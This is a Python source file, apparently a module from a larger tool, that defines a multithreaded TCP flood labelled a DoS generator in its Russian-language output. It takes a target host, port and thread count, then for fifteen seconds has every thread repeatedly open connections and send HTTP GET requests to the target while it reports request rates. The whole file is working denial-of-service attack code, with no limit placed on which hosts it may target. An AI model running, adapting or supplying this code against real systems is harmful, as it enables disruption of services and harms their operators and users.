# -*- coding: utf-8 -*-
import time
import urllib.parse
import socket
import threading
import runtime as rt


def tool_ddos(target_and_port, results):
    if len(target_and_port) >= 3:
        target, port_text, threads_text = target_and_port[0], target_and_port[1], target_and_port[2]
    else:
        target, port_text, threads_text = target_and_port[0], target_and_port[1], ""
    host = target.strip()
    if not host:
        results.append('# ошибка: не указан целевой хост (автозапуск запрещён)')
        return
    if '://' in host:
        host = urllib.parse.urlparse(host).hostname or host
    if ':' in host and (not port_text.strip()):
        host, port_text = host.rsplit(':', 1)
    try:
        port = int(port_text.strip())
        if not 1 <= port <= 65535:
            raise ValueError
    except ValueError:
        port = 80
        results.append('# порт не указан или некорректен, используется 80')
    try:
        active_threads = rt.set_threads(threads_text if str(threads_text).strip() else rt.threads)
    except ValueError as e:
        results.append(f'# ошибка настройки потоков: {e}')
        return
    duration = 15
    results.append(f'[+] DoS генератор: {host}')
    results.append(f'# режим: tcp  хост: {host}  порт: {port}')
    results.append(f'# потоков (rt.threads): {active_threads}  длительность: {duration}с')
    stats = {'ok': 0, 'err': 0, 'running': True}
    lock = threading.Lock()

    def worker():
        endt = time.time() + duration
        while time.time() < endt and stats['running']:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(2)
                s.connect((host, port))
                s.sendall(b'GET / HTTP/1.0\r\n\r\n')
                s.close()
                with lock:
                    stats['ok'] += 1
            except Exception:
                with lock:
                    stats['err'] += 1

    ts = [threading.Thread(target=worker, daemon=True) for _ in range(active_threads)]
    for t in ts:
        t.start()
    start = time.time()
    while time.time() - start < duration:
        time.sleep(1)
        elapsed = time.time() - start
        rps = stats['ok'] / elapsed if elapsed else 0
        rt.state['tool_status'] = f"ok={stats['ok']} err={stats['err']} rps={rps:.0f} t={elapsed:.0f}/{duration}с"
        rt.state['tool_results'] = [
            f'[+] DoS генератор: {host}',
            f'# режим: tcp  хост: {host}  порт: {port}',
            f'# потоков (rt.threads): {active_threads}  длительность: {duration}с',
            f'# прошло: {elapsed:.0f}/{duration}с',
            f"# успешно: {stats['ok']}  ошибок: {stats['err']}",
            f'# rps: {rps:.0f}',
        ]
    stats['running'] = False
    for t in ts:
        t.join(timeout=2)
    dur = time.time() - start
    results.clear()
    results.extend([
        f'[+] DoS генератор: {host}',
        f'# режим: tcp  хост: {host}  порт: {port}',
        f'# потоков (rt.threads): {active_threads}  длительность: {duration}с',
        f'# фактическая длительность: {dur:.1f}с',
        f"# успешных запросов: {stats['ok']}",
        f"# ошибок: {stats['err']}",
        f"# средний rps: {(stats['ok'] / dur if dur else 0):.1f}",
    ])
